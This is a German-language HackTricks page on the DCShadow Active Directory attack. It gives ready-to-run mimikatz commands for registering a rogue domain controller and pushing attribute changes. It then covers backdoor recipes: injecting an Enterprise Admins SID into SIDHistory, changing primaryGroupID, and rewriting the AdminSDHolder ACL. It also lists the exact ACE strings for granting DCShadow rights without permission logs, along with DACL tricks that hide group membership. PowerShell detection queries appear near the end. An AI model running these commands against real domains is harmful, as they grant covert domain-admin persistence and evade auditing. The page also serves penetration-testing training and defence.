# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Es registriert einen **neuen Domänencontroller** in AD und verwendet ihn, um **Attribute zu übertragen** (SIDHistory, SPNs usw.) auf festgelegten Objekten, **ohne** **Protokolle** zu den **Änderungen** zu hinterlassen. Du benötigst **DA-Berechtigungen** und musst dich in der **Stammdomäne** befinden.\
Beachten Sie, dass bei Verwendung falscher Daten ziemlich hässliche Protokolleinträge erscheinen.<sup>[[2]](#references)</sup>

Für den Angriff benötigen Sie zwei Mimikatz-Instanzen. Eine davon startet die RPC-Server mit SYSTEM-Berechtigungen (hier müssen Sie die gewünschten Änderungen angeben), die andere Instanz wird verwendet, um die Werte zu übertragen:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Beachten Sie, dass **`elevate::token`** in einer `mimikatz1`-Sitzung nicht funktioniert, da dadurch die Berechtigungen des Threads erhöht werden, wir jedoch die **Berechtigungen des Prozesses** erhöhen müssen.\
Sie können auch ein „LDAP“-Objekt auswählen: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Sie können die Änderungen mit einem DA-Konto oder einem Benutzer mit den folgenden Mindestberechtigungen übertragen:

- Für das **Domänenobjekt**:
  - _DS-Install-Replica_ (Replikat in der Domäne hinzufügen/entfernen)
  - _DS-Replication-Manage-Topology_ (Replikationstopologie verwalten)
  - _DS-Replication-Synchronize_ (Replikation synchronisieren)
- Für das **Standorteobjekt** (und dessen untergeordnete Objekte) im **Konfigurationscontainer**:
  - _Untergeordnetes Element erstellen und untergeordnetes Element löschen_
- Für das Objekt des **Computers, der als DC registriert ist**:
  - _WriteProperty_ (nicht Write)
- Für das **Zielobjekt**:
  - _WriteProperty_ (nicht Write)

Mit [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) können Sie einem Benutzer ohne Berechtigungen diese Rechte erteilen (beachten Sie, dass dadurch einige Protokolleinträge entstehen). Dies ist deutlich restriktiver als DA-Berechtigungen.\
Zum Beispiel: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Das bedeutet, dass der Benutzername _**student1**_ , wenn er auf dem Computer _**mcorp-student1**_ angemeldet ist, über DCShadow-Berechtigungen für das Objekt _**root1user**_ verfügt.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Mit DCShadow Hintertüren erstellen

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Missbrauch der primären Gruppe, Aufzählungslücken und Erkennung

- `primaryGroupID` ist ein separates Attribut und nicht Teil der `member`-Liste der Gruppe. DCShadow/DSInternals kann es direkt schreiben (z. B. `primaryGroupID=512` für **Domänen-Admins** setzen), ohne dass LSASS auf dem Rechner dies erzwingt. AD **verschiebt** den Benutzer jedoch weiterhin: Bei einer Änderung der PGID wird die Mitgliedschaft in der vorherigen primären Gruppe immer entfernt (gleiches Verhalten bei jeder Zielgruppe), sodass die Mitgliedschaft in der alten primären Gruppe nicht beibehalten werden kann.<sup>[[1]](#references)</sup>
- Standardtools verhindern, dass ein Benutzer aus seiner aktuellen primären Gruppe entfernt wird (`ADUC`, `Remove-ADGroupMember`). Daher erfordert eine Änderung der PGID in der Regel direkte Verzeichnisschreibvorgänge (DCShadow/`Set-ADDBPrimaryGroup`).
- Die Mitgliedschaftsberichte sind uneinheitlich:
  - **Berücksichtigen** Mitglieder, die sich aus der primären Gruppe ergeben: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Berücksichtigen nicht** Mitglieder, die sich aus der primären Gruppe ergeben: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit bei der Prüfung von `member`, `Get-ADUser <user> -Properties memberOf`.
- Rekursive Prüfungen können Mitglieder der primären Gruppe übersehen, wenn die **primäre Gruppe selbst verschachtelt ist** (z. B. wenn die PGID eines Benutzers auf eine verschachtelte Gruppe innerhalb von Domain Admins verweist); `Get-ADGroupMember -Recursive` oder rekursive LDAP-Filter geben diesen Benutzer nicht zurück, sofern die Rekursion nicht ausdrücklich primäre Gruppen auflöst.
- DACL-Tricks: Angreifer können **ReadProperty verweigern** für `primaryGroupID` beim Benutzer (oder für das Gruppenattribut `member` bei Gruppen, die nicht durch AdminSDHolder geschützt sind), wodurch die effektive Mitgliedschaft in den meisten PowerShell-Abfragen verborgen wird; `net group` löst die Mitgliedschaft weiterhin auf. Bei durch AdminSDHolder geschützten Gruppen werden solche Verweigerungen zurückgesetzt.

Beispiele für Erkennung und Überwachung:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Privilegierte Gruppen durch Abgleich der Ausgabe von `Get-ADGroupMember` mit `Get-ADGroup -Properties member` oder ADSI Edit überprüfen, um Abweichungen zu erkennen, die durch `primaryGroupID` oder verborgene Attribute verursacht werden.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception – DCShadow-Berechtigungen mithilfe von DCShadow vergeben (keine Protokolle über geänderte Berechtigungen)

Wir müssen am Ende die folgenden ACEs mit der SID unseres Benutzers hinzufügen:<sup>[[2]](#references)</sup>

- Für das Domänenobjekt:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Für das Computerobjekt des Angreifers: `(A;;WP;;;UserSID)`
- Für das Zielbenutzerobjekt: `(A;;WP;;;UserSID)`
- Für das Sites-Objekt im Configuration-Container: `(A;CI;CCDC;;;UserSID)`

So rufen Sie die aktuelle ACE eines Objekts ab: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

In diesem Fall müssen Sie **mehrere Änderungen** vornehmen, nicht nur eine. Verwenden Sie in der **mimikatz1-Sitzung** (RPC-Server) bei jeder Änderung den Parameter **`/stack`**. Anschließend müssen Sie nur einmal **`/push`** ausführen, um alle gestapelten Änderungen vom Rogue-Server anzuwenden.

[**Weitere Informationen zu DCShadow auf ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [TrustedSec – Abenteuer mit dem Verhalten, der Berichterstattung und der Ausnutzung primärer Gruppen](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [DCShadow-Artikel auf ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
